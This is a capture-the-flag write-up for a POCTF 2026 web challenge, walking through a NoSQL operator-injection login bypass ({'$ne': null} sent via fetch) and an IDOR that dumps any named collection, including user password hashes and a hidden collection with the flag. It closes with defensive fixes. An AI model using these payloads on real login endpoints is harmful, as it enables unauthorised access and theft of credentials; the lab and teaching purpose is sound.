---
event: POCTF 2026
category: Web
wave: 3
points: 109
status: solved
date: 2026-11-23
tags:
  - ctf/poctf
---

# No Structure Required

> [!info] Challenge
> **POCTF 2026** · Web · Wave 3 · 109 pts
> SecureNotes v1.0, an internal notes platform from a folded vendor. A login screen, a browse page, and "a collection of records they thought they'd deleted." You weren't issued credentials: *"See what the login accepts."* There's an entry your team is meant to find, and it's not in the obvious places.

> [!quote] Given
> - Target: `https://pointeroverflowctf.com/challenges/no-structure-required/notes-app/` (behind the POCTF platform login).
> - `POST login` takes JSON `{username, password}`.
> - Backend: "Whitmore Storage Engine v0.9 — document store, no schema required" (a MongoDB-style store).
> - A dev comment left in the page: *"login endpoint accepts application/json. The username + password keys are passed through to the query as-is."*

---

## 1 · NoSQL authentication bypass

The title ("No Structure Required") and the engine banner ("no schema required") both point at NoSQL. The dev comment is the confirmation: the login passes `username` and `password` straight into a document query. In a Mongo-style store, a JSON value can be a query **operator** instead of a string. So instead of a password, send operators that match any document:

```js
fetch('login', {
  method: 'POST',
  headers: { 'Content-Type': 'application/json' },
  body: JSON.stringify({ username: { "$ne": null }, password: { "$ne": null } }),
}).then(r => r.json());
// -> { ok: true, message: "Signed in as j.abernathy.", next: ".../dashboard" }
```

`$ne: null` matches every document, so the query returns the first user and logs you in with no credentials. You can also pin a specific account, which matters if you want the admin:

```json
{ "username": "sysadmin", "password": { "$ne": null } }   // -> "Signed in as sysadmin."
```

---

## 2 · Browse is an IDOR over collections

The dashboard points at `/browse?col=<name>`: *"Default collection is `notes`. Other collections may exist depending on your role."* In practice the endpoint dumps **any** collection you name, in full, with no authorization and no allowlist:

- `?col=notes` returns every note from every owner (not just yours).
- `?col=users` returns every user record **including password hashes**:

```json
{"_id": 3, "username": "sysadmin", "role": "admin", "password": "C5ED57DDE173", "email": "sysadmin@securenotes.local"}
```

`notes` and `users` are the obvious collections. The challenge says the entry is *not* in the obvious places, so the flag sits in a collection that nothing links to. System catalogs (`system.namespaces`, etc.) aren't exposed, and role made no difference, so it comes down to guessing the name. A short wordlist lands it: **`secrets`**.

```
GET /browse?col=secrets
```

> [!success] secrets collection
> ```json
> {
>   "_id": 1,
>   "label": "team-flag",
>   "flag": "POCTF{78.1511.73867f3b6a9cd891.CQADKCXKDO3UR2UWJRVHUCJ5IK}",
>   "note": "Do not share. This is the token the compliance auditor requested. If you can see this, please close the page and return to the login screen."
> }
> ```

---

## 🚩 Flag

> [!check] Solved
> `POCTF{78.1511.73867f3b6a9cd891.CQADKCXKDO3UR2UWJRVHUCJ5IK}`

---

## 💡 Lessons

> [!tip]- Click to expand
> - **NoSQL operator injection.** When request JSON is passed into a document query untyped, a value like `{"$ne": null}` or `{"$gt": ""}` stops being data and becomes a query operator. `$ne: null` on username and password matches any user and bypasses auth entirely. Fix: cast `username`/`password` to strings (or validate types) before they touch the query, so operators can't be injected.
> - **Broken access control on a client-named collection.** `?col=<name>` lets the client pick which MongoDB collection to read, with no per-user authorization and no allowlist. That is an IDOR: any logged-in user reads everything, including other people's notes, every user's password hash, and an unlinked `secrets` collection. Fix: never let the client name the collection; serve a fixed set, authorize each read by owner, and keep secrets out of a store the app can enumerate.
> - Recon tells that paid off: the title and the "no schema" banner named the bug class, and a dev comment left in the HTML spelled out the injection. Read the page source.
> - Related: [[W1-The Shape of Query]], [[W2-Poisoned Well]], [[W5-The Apparatus, Levitation]]
